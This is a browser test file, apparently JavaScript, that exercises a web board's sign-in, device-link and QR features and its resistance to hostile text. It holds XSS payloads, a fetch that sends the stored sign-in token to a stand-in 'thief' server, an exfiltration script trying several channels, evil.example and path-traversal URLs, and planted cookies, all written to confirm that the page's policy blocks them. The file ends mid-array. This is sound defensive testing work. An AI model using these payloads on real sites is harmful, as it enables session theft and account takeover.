// What the owner's page does in a real browser. `tests/page.rs` runs this and serves the board: one
// JSON line on stdout is a step for it, one line on stdin its result.

import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { createServer } from "node:http";
import { createInterface } from "node:readline";
import { Browser, until } from "./browser.mjs";
import { httpsInFrontOf } from "./https.mjs";

const replies = createInterface({ input: process.stdin })[Symbol.asyncIterator]();
/** Without its Rust side there is nothing left to test, and Chrome must not stay behind. */
process.stdin.on("end", () => process.exit(1));
setTimeout(() => {
  console.error("the browser test takes too long");
  process.exit(1);
}, 180_000).unref();

async function board(step, fields = {}) {
  console.log(JSON.stringify({ do: step, ...fields }));
  return JSON.parse((await replies.next()).value);
}

const T1 = "2026-12-21T09:00:00Z";
const T2 = "2026-12-21T09:30:00Z";
const OPTIONS = [
  { key: "a", label: "Keep", detail: "One week of work." },
  { key: "b", label: "Remove", detail: "One hour of work." },
];
const askOf = (id, more = {}) => ({
  title: `Title ${id}`, question: `Question ${id}?`, status: "open", createdAt: T1, role: "engineering",
  options: OPTIONS, recommended: "a", ...more,
});
const push = (id, more) => board("push", { id, ask: askOf(id, more) });
const answerTo = (id) => board("answer", { id });

const browser = await Browser.start();
let base;

/** Another service on this computer: what a stolen sign-in would go to. */
const thief = { got: [], cookies: [] };
const service = createServer((request, reply) => {
  thief.got.push(request.url.slice(1));
  thief.cookies.push(request.headers.cookie ?? "");
  reply.setHeader("Content-Type", "text/html");
  if (thief.plants) reply.setHeader("Set-Cookie", thief.plants);
  reply.end("<!doctype html><title>Another service</title>");
});
await new Promise((ready) => service.listen(0, "127.0.0.1", ready));
service.unref();
thief.address = `http://127.0.0.1:${service.address().port}`;

/** A tab of a browser that is signed in. */
async function openTab(options) {
  const page = await browser.open(base, options);
  await page.before(`localStorage.setItem("keelboard.sign-in", ${JSON.stringify(await board("signed-in"))})`);
  return page;
}

/** A new board with these asks, and a tab that shows them. */
async function show(ids, options) {
  base = await board("fresh");
  for (const id of ids) await push(id);
  const page = await openTab(options);
  await page.load();
  await page.until("the asks show", `document.querySelectorAll(".card").length === ${ids.length}`);
  return page;
}

/** Expressions for one card, found by the title the owner sees. */
const card = (id) => `[...document.querySelectorAll(".card")].find((c) => c.querySelector("h2").innerText.includes("Title ${id}"))`;
const text = (id) => `(${card(id)}?.innerText ?? "")`;
const says = (id, what) => `${text(id)}.includes(${JSON.stringify(what)})`;
const button = (id, name) => `[...(${card(id)}?.querySelectorAll("button") ?? [])].find((b) => b.offsetParent && b.innerText.includes(${JSON.stringify(name)}))`;
const expanded = (id) => `${card(id)}.querySelector("h2 button").ariaExpanded === "true"`;
const tagged = (id, tag) => `${card(id)}.querySelector("h2 .tag").innerText === ${JSON.stringify(tag)}`;
const note = (id) => `${card(id)}.querySelector("textarea").value`;
const click = (page, id, name) => page.get(`${button(id, name)}.click()`);

async function open(page, id) {
  await page.get(`${card(id)}.closest("#fold-body[hidden]") && document.getElementById("fold-head").click()`);
  if (!(await page.get(expanded(id)))) await click(page, id, "Title");
}

/** Chooses, writes and sends, as with a mouse. */
async function answer(page, id, choice, words) {
  await open(page, id);
  if (choice) await page.get(`${card(id)}.querySelector("input[value=${choice}]").click()`);
  await page.get(`${card(id)}.querySelector("textarea").focus()`);
  if (words) await page.type(words);
  await click(page, id, "Send answer");
}

/** Sends an answer the board refuses: the page says why and keeps the text. */
async function sendRefused(page, id, why) {
  await answer(page, id, "b", `text for ${id}`);
  await page.until(`${id} is explained`, says(id, why));
  assert.equal(await page.get(note(id)), `text for ${id}`);
}

const DOOR = `document.getElementById("door").hidden === false`;

async function signIn(page, key) {
  await page.until("the form shows", `${DOOR} && document.getElementById("sign-in-send").disabled === false`);
  await page.get(`document.getElementById("key").focus(); document.getElementById("key").select()`);
  await page.type(key);
  await page.press("Enter");
}

// ---- for "Add a device" and the notice ----

const shows = (what) => `document.body.innerText.includes(${JSON.stringify(what)})`;
const press = (page, id) => page.get(`document.getElementById("${id}").click()`);
const LINK = `document.getElementById("device-link").textContent`;
const OFFER = `Boolean(document.getElementById("offer-send").offsetParent)`;
const NEWS = `Boolean(document.getElementById("news").offsetParent)`;
const BACKUPS = `(document.getElementById("backups").offsetParent ? document.getElementById("backups").innerText : "")`;
/** In place of the real one, which belongs to whoever runs the test. */
const CLIPBOARD = `Object.defineProperty(navigator, "clipboard", { value: { writeText: async (text) => { window.copied = text; } } })`;

async function linkOn(page) {
  await page.until("a link shows", LINK);
  return page.get(LINK);
}

async function send(path, body, signedIn) {
  const headers = { "Content-Type": "application/json", ...(signedIn && { Authorization: `Bearer ${signedIn}` }) };
  return fetch(`${base}/api/${path}`, { method: "POST", headers, body: JSON.stringify(body) });
}

/** Another browser signs in with the owner's key. */
const enter = async () => (await (await send("sign-in", { key: await board("key") })).json()).signIn;
const useLink = async (link) => (await send("sign-in", { code: new URL(link).hash.slice(1) })).status;
const newLink = async (by) => `${base}/#${(await (await send("device-code", {}, by)).json()).code}`;

/** What the board tells the browser of the bench. */
async function signInsOf(address) {
  const headers = { Authorization: `Bearer ${await board("signed-in")}` };
  return (await (await fetch(`${address}/api/board`, { headers })).json()).signIns;
}

/** Not in the address, the tab's history, the page or what it stores. */
async function noCodeLeft(page, link) {
  assert.equal(await page.get("location.href"), `${new URL(link).origin}/`);
  const { entries } = await page.send("Page.getNavigationHistory");
  assert.deepEqual(entries.filter(({ url }) => url.includes("kbd_")), []);
  const kept = `JSON.stringify([document.documentElement.outerHTML, { ...localStorage }, { ...sessionStorage }, history.state, document.cookie])`;
  assert.equal((await page.get(kept)).includes("kbd_"), false, "the code is still in the page");
}

const QR_HASHES = [
  [63, "e682016daafa"], [84, "9b344ed85188"], [85, "a89c43c92165"], [106, "4e189ae53976"], [107, "9105b9febd66"],
  [122, "018f0e292548"], [123, "c3c367257494"], [152, "77e8b85accee"], [153, "5fc46eb59f86"], [180, "1fffe671a27e"],
  [181, "15d131b220a3"], [213, "c8031b0a3fde"], [214, "6085335b6d76"], [251, "4f287fe67bcd"], [252, "f8544f8e7758"],
  [287, "549a8c57af8e"], [288, "d550acba85dd"], [331, "53b1e28f414a"], [332, "9901895b9768"], [362, "ca76b30f19ba"],
  [363, "14c576ae7384"], [412, "d3ed3fd39099"],
];

/** An answer that doesn't come from this page, but from another device. */
async function sendAnswer(id, fields) {
  const headers = { "Content-Type": "application/json", Authorization: `Bearer ${await board("signed-in")}` };
  const body = JSON.stringify({ ...fields, for: T1 });
  const reply = await fetch(`${base}/api/asks/${id}/answer`, { method: "POST", headers, body });
  assert.equal(reply.status, 200);
}

// ---- for what becomes of an answer ----

/** An agent with a token of its own. `listen` waits for the owner as a program does, until `hangUp`. */
async function agentOf(role) {
  const headers = { Authorization: `Bearer ${await board("agent", { role })}` };
  const at = base;
  const inbox = async (query = "", signal = undefined) =>
    (await fetch(`${at}/api/agent/inbox${query}`, { headers, signal })).json();
  return {
    inbox,
    async listen() {
      const { cursor } = await inbox();
      const line = new AbortController();
      const heard = inbox(`?since=${cursor}`, line.signal).catch(() => null);
      return { heard, hangUp: () => line.abort() };
    },
  };
}

const LISTENS = "An agent is listening for your answer.";
const NOBODY = "No agent is listening right now. The board keeps your answer until one asks for it.";
const FOLD = `(document.getElementById("fold").offsetParent ? document.getElementById("fold").innerText : "")`;
const folded = (id) => `Boolean(${card(id)}?.closest("#fold-list"))`;
const top = (page, id) => page.get(`Math.round(${card(id)}.getBoundingClientRect().top)`);
/** The answer of the box that asks before something that isn't undone. */
const reply = (page, name) => page.get(`[...document.querySelectorAll(".confirm button")].find((b) => b.innerText === ${JSON.stringify(name)}).click()`);

async function visit(page, hidden) {
  await page.get(`Object.defineProperty(document, "hidden", { value: ${hidden}, configurable: true });
    document.dispatchEvent(new Event("visibilitychange"))`);
}

/** The owner goes to another tab and comes back. */
async function comeBack(page) {
  await visit(page, true);
  await visit(page, false);
}

/** Answered, settled, and long out of the way. */
async function settled(id, more = {}) {
  await push(id);
  await sendAnswer(id, { choice: "a" });
  await board("settle", { id, ...more });
}

// ---- hostile text ----

const HOSTILE = ["name", "title", "question", "why", "blocks", "context", "label", "detail", "picture", "download", "missing", "record", "reason"];
const payload = (field) => `<img src=x onerror="pwn('${field}')"><b>\u202E${field}</b>`;
const PNG = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";

/** Gives back what the hostile text would steal. */
async function hostileBoard() {
  base = await board("fresh", { name: payload("name") });
  thief.got.length = 0;
  const steal = `fetch('${thief.address}/'+localStorage.getItem('keelboard.sign-in'),{mode:'no-cors'})`;
  const picture = await board("blob", { type: "image/png", bytes: [...Buffer.from(PNG, "base64")] });
  const download = await board("blob", { type: "text/html", bytes: [...Buffer.from("<script>pwn('file')</script>")] });
  const missing = await board("blob", { type: "image/gif", bytes: [0] });
  const wide = "w".repeat(400);
  await push("hostile", {
    title: payload("title"),
    question: payload("question"),
    why: payload("why"),
    blocks: `${payload("blocks")} ${wide}`,
    context: [`${payload("context")}<img src=x onerror="${steal}">`, wide, "javascript:pwn('link')", "</p></section><script>pwn('script')</script>"],
    options: [{ key: "a", label: payload("label"), detail: payload("detail") }, { key: "b", label: wide }],
    files: [
      { name: payload("picture"), url: picture },
      { name: payload("download"), url: download },
      { name: payload("missing"), url: missing },
    ],
    project: { hidden: true },
  });
  await board("lose", { url: missing });
  // The card then names the option in its heading too.
  await sendAnswer("hostile", { choice: "a" });
  await settled("recorded", { record: payload("record") });
  await push("taken-back");
  await board("withdraw", { id: "taken-back", reason: payload("reason") });
  return board("signed-in");
}

/** Loads the hostile board and gives back the fields whose text ran as code. */
async function whatRan(page) {
  await page.before("window.ran = []; window.pwn = (field) => window.ran.push(field);");
  await page.load();
  await page.until("the ask shows", `document.querySelector(".card")`);
  // An image that fails does so after the page is there.
  await new Promise((done) => setTimeout(done, 500));
  return page.get("window.ran");
}

const checks = {
  async "hostile text stays text, in every field and at phone width"() {
    await hostileBoard();
    const page = await openTab({ phone: true });
    assert.deepEqual(await whatRan(page), []);
    assert.deepEqual(thief.got, [], "the sign-in left the page");
    const shown = await page.get("document.body.textContent");
    assert.equal(await page.get(`document.querySelector("h2 .tag").textContent`), `Answered: ${payload("label")}`);
    await page.get(`document.querySelector("h2 button").click()`);
    for (const field of HOSTILE) assert(shown.includes(payload(field)), `${field} isn't shown as it was written`);
    assert(shown.includes("This ask has project data that this page doesn't show."));
    assert.equal(await page.get(`document.querySelectorAll("b, #list script, .card iframe").length`), 0);
    assert.equal(await page.get(`document.images.length`), 1, "only the picture itself");
    await page.until("the picture loads", "document.images[0].naturalWidth === 1");
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    assert.deepEqual(page.problems.filter((p) => /policy|trusted/i.test(p ?? "")), []);
    return page;
  },

  async "the same text runs where the page uses innerHTML, and the policy alone stops that too"() {
    const stolen = await hostileBoard();
    const html = await (await fetch(base)).text();
    const files = { "/": { type: "text/html", body: html } };
    const scripts = [...html.matchAll(/<script src="([^"]+)"/g)].map(([, path]) => path);
    for (const path of scripts) {
      const script = await (await fetch(`${base}${path}`)).text();
      const careless = script.replaceAll("textContent:", "innerHTML:").replaceAll(".textContent =", ".innerHTML =");
      files[path] = { type: "text/javascript", body: careless };
    }
    const replace = (paths) => ({ url }) => {
      const { pathname } = new URL(url);
      return paths.includes(pathname) ? files[pathname] : null;
    };
    const page = await openTab();
    await page.intercept(`${base}/*`, replace([...scripts, "/"]));
    const all = await whatRan(page);
    const ran = new Set(all);
    assert.equal(all.filter((field) => field === "label").length, 2, "in the option and in the card's heading");
    assert.deepEqual(HOSTILE.filter((field) => !ran.has(field)), [], "fields this test can't see");

    await until("the sign-in is stolen", () => thief.got.includes(stolen));
    thief.got.length = 0;

    const guarded = await openTab();
    await guarded.before("window.ran = []; window.pwn = (f) => window.ran.push(f);");
    await guarded.intercept(`${base}/*`, replace(scripts));
    await guarded.load();
    await until("the policy refuses", () => guarded.problems.some((problem) => /TrustedHTML/.test(problem)));
    assert.deepEqual(await guarded.get("window.ran"), []);
    await page.close();
    // And if a script did run: it can read the sign-in, but these ways out are shut.
    await guarded.get(`(() => {
      const to = "${thief.address}/" + localStorage.getItem("keelboard.sign-in");
      fetch(to, { mode: "no-cors" }).catch(() => {});
      navigator.sendBeacon(to);
      new Image().src = to;
      const add = (tag, props) => document.body.append(Object.assign(document.createElement(tag), props));
      add("link", { rel: "stylesheet", href: to });
      add("iframe", { src: to });
      add("form", { action: to, method: "post", id: "out" });
      document.getElementById("out").submit();
      try { new WebSocket(to.replace("http", "ws")); } catch {}
    })()`);
    await until("the policy refuses each", () => ["connect-src", "img-src", "style-src", "form-action", "default-src"]
      .every((rule) => guarded.problems.some((problem) => problem?.includes(rule))));
    await new Promise((done) => setTimeout(done, 300));
    assert.deepEqual(thief.got, [], "the sign-in left the page");
    // The browser reports these as requests too, before it refuses them.
    guarded.requests = guarded.requests.filter(({ url }) => !url.includes(thief.address.slice("http".length)));
    return guarded;
  },

  async "a file address that isn't a stored file is never used, and an instant poll is no busy loop"() {
    base = await board("fresh");
    const files = ["javascript:pwn()", "https://evil.example/x.png", "//evil.example/x", "/_blob/../api/board", "data:text/html,x", `/#kbd_${"0".repeat(64)}`]
      .flatMap((url) => ["picture", "sound", "video", "download", "other"].map((kind) => ({ name: "bad", url, kind })));
    const asks = [{ id: "x", ...askOf("x", { files }) }];
    const body = JSON.stringify({ name: null, now: T2, cursor: 1, asks, answers: {} });
    const page = await openTab();
    await page.intercept(`${base}/api/board*`, () => ({ body }));
    await page.load();
    await page.until("the ask shows", `${card("x")}`);
    assert.equal(await page.get(`${text("x")}.split("File no longer on the board").length - 1`), files.length);
    assert.equal(await page.get(`document.querySelectorAll(".card [src], .card [href]").length`), 0);
    await new Promise((done) => setTimeout(done, 2_500));
    const polls = page.requests.filter(({ url }) => url.includes("/api/board")).length;
    assert(polls <= 5, `${polls} polls in under 3 s`);
    return page;
  },

  // ---- signing in and out ----

  async "a board without a key says what to run, and the key that makes opens it"() {
    base = await board("fresh");
    await push("one");
    await board("no-key");
    const page = await browser.open(base, { phone: true });
    await page.load();
    await page.until("the page says so", `document.body.innerText.includes("This board has no owner's key yet.")`);
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    const small = `[...document.querySelectorAll("button, summary, select, #key")].filter((b) => b.offsetParent && b.offsetHeight < 44).length`;
    assert.equal(await page.get(small), 0, "too small for a thumb");
    const command = `document.getElementById("copy-command").innerText`;
    const start = "docker exec keelboard keelboard owner-key --copy | ";
    const programs = { mac: "pbcopy", wayland: "wl-copy", x11: "xclip -sel clip", windows: "clip" };
    for (const [system, program] of Object.entries(programs)) {
      await page.get(`(() => {
        const choice = document.getElementById("system");
        choice.value = "${system}";
        choice.dispatchEvent(new Event("change"));
      })()`);
      assert.equal(await page.get(command), start + program);
      assert.equal(await page.get(`document.body.innerText.includes("hasn't been tried")`), system === "windows");
      assert.equal(await page.get("document.documentElement.scrollWidth"), 375, `${system} scrolls sideways`);
    }
    assert(await page.get(`document.body.innerText.includes("If yours has another name, put that there.")`));
    assert.equal(await page.get(`document.body.textContent.includes("Title one")`), false, "an ask shows");
    await board("new-key");
    await signIn(page, await board("key"));
    await page.until("the board shows", card("one"));
    return page;
  },

  async "the page picks the command for the system it runs on"() {
    base = await board("fresh");
    const agent = (system) => `Mozilla/5.0 (${system}) AppleWebKit/537.36`;
    const cases = [
      ["macOS", "MacIntel", agent("Macintosh"), "mac"],
      ["", "Win32", agent("Windows NT 10.0"), "windows"],
      ["Linux", "Linux x86_64", agent("X11; Linux x86_64"), "wayland"],
      ["", "Linux armv81", agent("Linux; Android 16"), "mac"],
      ["", "iPhone", agent("iPhone"), "mac"],
    ];
    let page;
    for (const [brand, platform, userAgent, system] of cases) {
      await page?.close();
      page = await browser.open(base);
      const told = { userAgentData: { platform: brand }, platform, userAgent };
      await page.before(`for (const [name, value] of Object.entries(${JSON.stringify(told)}))
        Object.defineProperty(navigator, name, { value });`);
      await page.load();
      await page.until("the form shows", DOOR);
      assert.equal(await page.get(`document.getElementById("system").value`), system, userAgent);
    }
    return page;
  },

  async "the owner's key signs in, and stays in no address, history, storage or text"() {
    base = await board("fresh");
    await push("one");
    const key = await board("key");
    const page = await browser.open(base);
    await page.load();
    await page.until("the form shows", `document.activeElement.id === "key"`);
    const field = await page.get(`(() => {
      const { type, autocomplete, name, form } = document.getElementById("key");
      const user = form.querySelector("input[autocomplete=username]").value;
      return { type, autocomplete, name, user, method: form.method };
    })()`);
    assert.deepEqual(field, { type: "password", autocomplete: "current-password", name: "", user: "owner", method: "post" });
    const spoken = await page.spoken();
    assert(spoken.some((n) => n.role === "textbox" && n.name === "Owner's key"), "the field has no name");

    await page.press("Enter");
    await page.until("an empty form is explained", `document.body.innerText.includes("Paste the owner's key.")`);
    for (const wrong of ["x", `kbo_${"0".repeat(64)}`, await board("signed-in")]) {
      await signIn(page, wrong);
      const told = `document.getElementById("sign-in-problem").textContent`;
      await page.until("a wrong key is refused", `${told} === "This key doesn't work."`);
      await page.get(`document.getElementById("sign-in-problem").textContent = ""`);
    }
    assert.equal(await page.get(`document.querySelectorAll(".card").length`), 0);

    const pages = await page.get("history.length");
    // As it comes from a terminal, with what is around it.
    await signIn(page, ` ${key}\n`);
    await page.until("the board shows", card("one"));
    assert.equal(await page.get("history.length"), pages);
    assert.equal(await page.get("location.href"), `${base}/`);
    const kept = `JSON.stringify([document.documentElement.outerHTML, document.body.innerText, { ...localStorage },
      { ...sessionStorage }, [...document.querySelectorAll("input")].map((i) => i.value), document.cookie])`;
    assert.equal((await page.get(kept)).includes(key), false, "the key is still in the page");
    assert.equal(await page.get("document.cookie"), "", "a script can read the files cookie");
    for (const { url } of page.requests) assert(!url.includes("kbo_") && !url.includes("kbs_"), url);
    const sent = page.requests.filter((r) => r.postData?.includes(key));
    assert.deepEqual(sent.map((r) => new URL(r.url).pathname), ["/api/sign-in"]);
    assert(await page.get(`document.getElementById("session").innerText.includes("Signed in on 2 browsers, the last one just now")`));

    await page.load();
    await page.until("a reload keeps the sign-in", card("one"));
    return page;
  },

  async "a sign-in that ends hides the board and keeps the unsent text"() {
    base = await board("fresh");
    for (const id of ["one", "two"]) await push(id);
    const page = await browser.open(base);
    await page.load();
    await signIn(page, await board("key"));
    await page.until("the board shows", card("two"));
    await open(page, "two");
    await page.get(`${card("two")}.querySelector("textarea").focus()`);
    await page.type("my own words");
    await board("expire");
    await click(page, "two", "Send answer");
    await page.until("the page says so", `document.body.innerText.includes("Your sign-in has ended. Text you haven't sent is kept.")`);
    assert.equal(await page.get(`document.body.textContent.includes("Title")`), false, "the board still shows");
    assert.equal(await page.get(`localStorage.length`), 0);
    assert.equal(await answerTo("two"), null);
    await signIn(page, await board("key"));
    await page.until("the text is back", `${card("two")} && ${note("two")} === "my own words"`);
    await click(page, "two", "Send answer");
    await page.until("it is sent", tagged("two", "Answered in your own words"));

    // An open poll learns of it too, with nothing pressed.
    await board("expire");
    await push("three");
    await page.until("the form is back", DOOR);
    assert.equal(await page.get(`document.body.textContent.includes("Title")`), false);
    return page;
  },

  async "signing out closes the board in each tab of this browser"() {
    base = await board("fresh");
    await push("one");
    const page = await browser.open(base);
    await page.load();
    await signIn(page, await board("key"));
    await page.until("the board shows", card("one"));
    const beside = await browser.open(base, { beside: page });
    await beside.load();
    await beside.until("another tab is signed in too", card("one"));
    const press = (id) => page.get(`document.getElementById("${id}").click()`);
    const shut = (tab) => tab.until("the form shows",
      `${DOOR} && !document.body.textContent.includes("Title one")`);

    await board("stop");
    await press("sign-out");
    await page.until("it says that it failed", `document.body.innerText.includes("Not signed out. Try again.")`);
    assert(await page.get(`Boolean(${card("one")})`));
    await board("start");
    await press("sign-out");
    await shut(page);
    await shut(beside);
    assert.equal(await page.get("document.title"), "Board");

    await signIn(page, await board("key"));
    await page.until("the board shows", card("one"));
    await beside.until("in the other tab too", card("one"));

    // Another tab has signed in again, and this one hears of it only from the storage itself.
    const own = await page.get(`localStorage.getItem("keelboard.sign-in")`);
    await page.get(`localStorage.setItem("keelboard.sign-in", ${JSON.stringify(await board("signed-in"))})`);
    const headers = { "Content-Type": "application/json", Authorization: `Bearer ${own}` };
    const ended = await fetch(`${base}/api/sign-out`, { method: "POST", headers, body: `{"everywhere":false}` });
    assert.equal(ended.status, 204);
    await push("two");
    await page.until("the newer sign-in is used", card("two"));
    assert.equal(await page.get(`localStorage.getItem("keelboard.sign-in")`), await board("signed-in"));

    await press("sign-out-everywhere");
    await shut(page);
    await shut(beside);
    const other = await fetch(`${base}/api/board`, { headers: { Authorization: `Bearer ${await board("signed-in")}` } });
    assert.equal(other.status, 401, "another browser is still signed in");
    return page;
  },

  async "a service on another port gets no sign-in, and a cookie it plants costs only a picture"() {
    base = await board("fresh");
    const url = await board("blob", { type: "image/png", bytes: [...Buffer.from(PNG, "base64")] });
    await push("one", { files: [{ name: "a picture", url }] });
    const page = await browser.open(base);
    await page.load();
    await signIn(page, await board("key"));
    const loads = `document.images[0]?.naturalWidth === 1`;
    await page.until("the picture loads", loads);
    const { cookies } = await page.send("Network.getCookies", { urls: [`${base}/_blob/x`] });
    const [{ name, value }] = cookies;
    assert.match(name, /^keelboard_files_[0-9a-f]{16}$/);

    const service = await browser.open(`${thief.address}/_blob/x`, { beside: page });
    thief.cookies.length = 0;
    thief.plants = `${name}=planted; Path=/_blob; HttpOnly`;
    await service.load();
    await service.until("it is there", `document.title === "Another service"`);
    assert(thief.cookies[0].includes(value), "browsers keep cookies apart by port now: ADR-0011 can change");
    assert.equal(await service.get("localStorage.length"), 0);
    const tried = await fetch(`${base}/api/board`, { headers: { Cookie: `${name}=${value}` } });
    assert.equal(tried.status, 401, "the cookie opens the board");

    // It is the planted one now, until the page reads the board again.
    const status = `fetch(${JSON.stringify(url)}, { cache: "no-store" }).then((r) => { window.status = String(r.status); })`;
    await page.get(`void ${status}`);
    await page.until("the planted cookie opens nothing", `window.status === "401"`);
    await page.load();
    await page.until("the next load brings the picture back", loads);
    return page;
  },

  // ---- adding a device ----

  async "a link signs another device in, on an HTTPS address and with its picture"() {
    const plain = await board("fresh");
    const url = await board("blob", { type: "image/png", bytes: [...Buffer.from(PNG, "base64")] });
    await push("one", { files: [{ name: "a picture", url }] });
    base = await httpsInFrontOf(plain);
    const page = await openTab();
    await page.before(CLIPBOARD);
    await page.load();
    await page.until("the board shows", card("one"));
    await page.tabTo("Add a device");
    await page.press("Enter");
    const link = await linkOn(page);
    assert.match(link, new RegExp(`^${base}/#kbd_[0-9a-f]{64}$`));
    assert(await page.get(shows("Scan this with your other device")));
    assert(await page.get(shows("It works once, for 5 more minutes.")));
    assert((await page.spoken()).some((n) => /^(img|image)$/.test(n.role) && n.name === "QR code with the link below"));
    assert(await page.get(`(() => {
      const dark = new Set(qrCode(${JSON.stringify(link)}).flatMap((row, y) => [...row].flatMap((m, x) => (m === "1" ? [(x + 4) + " " + (y + 4)] : []))));
      const drawn = [...document.querySelector("#device-qr path").getAttribute("d").matchAll(/M(\\d+) (\\d+)h(\\d+)v1h-\\d+z/g)]
        .flatMap(([, x, y, length]) => Array.from({ length }, (_, i) => (Number(x) + i) + " " + y));
      return drawn.length === dark.size && drawn.every((module) => dark.has(module));
    })()`), "the picture isn't the code of the link");
    await page.tabTo("Copy link");
    await page.press("Enter");
    await page.until("it is copied", `window.copied === ${JSON.stringify(link)} && ${shows("Link copied.")}`);

    const device = await browser.open(link, { phone: true });
    await device.load();
    await device.until("the page offers to sign in", OFFER);
    assert.equal(await device.focused(), "Sign in on this device");
    assert.equal(await device.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    assert.equal((await signInsOf(plain)).code.used, false, "opening the link was enough");
    await noCodeLeft(device, link);
    await device.press("Enter");
    await device.until("the board shows", card("one"));
    await device.until("the files cookie works", "document.images[0].naturalWidth === 1");
    await noCodeLeft(device, link);
    // Without `urlFragment`, which the browser reports here and sends to nobody.
    const carried = device.requests.filter((r) => JSON.stringify([r.url, r.headers, r.postData]).includes("kbd_"));
    assert.deepEqual(carried.map((r) => [new URL(r.url).pathname, r.url.includes("kbd_")]), [["/api/sign-in", false]]);
    assert.equal(await device.get(NEWS), false, "it is told of itself");

    await page.until("the first device says so", shows("This link has been used: a browser has signed in with it."));
    assert.equal(await page.get(`Boolean(document.querySelector("#device-qr svg"))`), false);
    await page.until("and tells its owner", NEWS);
    await page.load();
    await page.until("a reload doesn't hide the notice", NEWS);
    await page.tabTo("It was me");
    await page.press("Enter");
    await page.until("it is gone", `!${NEWS}`);
    assert.equal(await page.focused(), "Board", "the focus is lost");
    await page.load();
    await page.until("the board shows", `${card("one")} && document.getElementById("signed-in").innerText.includes("2 browsers")`);
    assert.equal(await page.get(NEWS), false, "a seen notice is back");

    // Used up: a third device is told, and gets the form.
    const late = await browser.open(link);
    await late.load();
    await late.until("the page offers to sign in", OFFER);
    await late.press("Enter");
    await late.until("it is refused", `${shows("This link doesn't work any more")} && ${DOOR} && !${OFFER}`);
    assert.equal(await late.get("document.activeElement.id"), "key");
    await late.close();
    await device.close();
    return page;
  },

  async "a link on this computer's own address says that no other device can open it"() {
    const page = await show(["one"], { phone: true });
    await press(page, "add-device");
    const link = await linkOn(page);
    assert.match(link, new RegExp(`^${base}/#kbd_`));
    assert(await page.get(shows("Only this computer can open this link")));
    assert(await page.get(shows("takes the address 127.0.0.1 for itself")));
    assert.equal(await page.get(`Boolean(document.querySelector("#device-qr svg"))`), false, "a phone could scan it");
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    const small = `[...document.querySelectorAll("#device button, #session button")].filter((b) => b.offsetParent && b.offsetHeight < 44).length`;
    assert.equal(await page.get(small), 0, "too small for a thumb");
    // Without a clipboard, as over plain HTTP, the link is at least selected.
    await page.get(`Object.defineProperty(navigator, "clipboard", { value: undefined })`);
    await press(page, "device-copy");
    await page.until("it is selected", `getSelection().toString() === ${JSON.stringify(link)}`);
    return page;
  },

  async "the panel knows what became of its link"() {
    const page = await show(["one"]);
    await press(page, "add-device");
    const first = await linkOn(page);
    await press(page, "device-close");
    assert.equal(await page.focused(), "Add a device");
    assert.equal(await page.get("document.documentElement.outerHTML.includes('kbd_')"), false, "a closed panel holds the link");
    await press(page, "add-device");
    assert.equal(await linkOn(page), first, "closing the panel ended the link");
    await press(page, "device-new");
    await page.until("another link shows", `${LINK} && ${LINK} !== ${JSON.stringify(first)}`);
    assert.equal(await useLink(first), 401, "the first one still works");

    const beside = await browser.open(base, { beside: page });
    await beside.load();
    await beside.until("the board shows", card("one"));
    await press(beside, "add-device");
    const third = await linkOn(beside);
    await page.until("the other tab's link has replaced it", shows("A newer link has replaced this one."));
    assert.equal(await page.get(LINK), "");

    await beside.get(`(() => { const now = Date.now; Date.now = () => now() + 6 * 60_000; showDevice(); })()`);
    assert(await beside.get(shows("This link has run out.")));
    assert.equal(await beside.get(LINK), "");
    assert.equal(await useLink(third), 200, "only this page's clock was wrong");

    await board("stop");
    await press(page, "device-new");
    await page.until("a failure is told", shows("No link was made. No connection. Try again."));
    await board("start");
    await press(page, "device-new");
    const last = await linkOn(page);
    await press(page, "sign-out");
    await page.until("the form shows", DOOR);
    await beside.until("in the other tab too", DOOR);
    assert.equal(await page.get(`document.documentElement.outerHTML.includes("kbd_")`), false);
    assert.equal(await page.get(`document.getElementById("device").hidden`), true);
    assert.equal(await useLink(last), 401, "the link outlived its sign-in");
    return page;
  },

  async "a link meets a browser that is signed in, one that was, and one without a connection"() {
    base = await board("fresh");
    await push("one");
    const maker = await board("signed-in");
    const page = await openTab();
    await page.load();
    await page.until("the board shows", card("one"));
    await page.get(`${card("one")}.querySelector("textarea").focus()`);
    await page.type("half a sentence");
    let link = await newLink(maker);
    // As pasted into the address bar of this tab: nothing is loaded again.
    await page.get("window.sameDocument = true");
    await page.send("Page.navigate", { url: link });
    await page.until("it says so", shows("This browser is signed in already, so it didn't use the link."));
    assert(await page.get("window.sameDocument"));
    await noCodeLeft(page, link);
    assert.equal(await page.get(note("one")), "half a sentence");
    assert.equal((await signInsOf(base)).code.used, false);
    await press(page, "unused-close");
    assert.equal(await page.get(shows("it didn't use the link")), false);
    await page.close();

    // The sign-in this browser kept has ended meanwhile: found on loading, or while the tab was open.
    const phone = await browser.open(base);
    await phone.load();
    await phone.until("the form shows", DOOR);
    await phone.get(`localStorage.setItem("keelboard.sign-in", "kbs_${"0".repeat(64)}")`);
    phone.url = link;
    await phone.send("Page.navigate", { url: "about:blank" });
    await phone.load();
    await phone.until("the link is offered", `${OFFER} && ${shows("Your sign-in has ended.")}`);
    await noCodeLeft(phone, link);

    // The connection goes: the link is kept for the next try.
    await board("stop");
    await press(phone, "offer-send");
    await phone.until("it says so", `${OFFER} && ${shows("No connection. Try again.")}`);
    await board("start");
    await press(phone, "offer-send");
    await phone.until("the board shows", card("one"));

    // Pasted into a tab that shows the form, and late.
    await press(phone, "sign-out");
    await phone.until("the form shows", DOOR);
    link = await newLink(maker);
    await board("code-late");
    await phone.send("Page.navigate", { url: link });
    await phone.until("the link is offered", OFFER);
    await press(phone, "offer-send");
    await phone.until("it is refused", `${shows("This link doesn't work any more")} && !${OFFER}`);
    await noCodeLeft(phone, link);
    return phone;
  },

  async "the text of an ask makes, reads and draws no code"() {
    base = await board("fresh");
    const code = `kbd_${"0".repeat(64)}`;
    const make = `fetch('/api/device-code',{method:'POST',headers:{'Content-Type':'application/json',Authorization:'Bearer '+localStorage.getItem('keelboard.sign-in')},body:'{}'})`;
    const read = `document.title=document.getElementById('device-link').textContent`;
    const texts = [
      `<img src=x onerror="${make}">`,
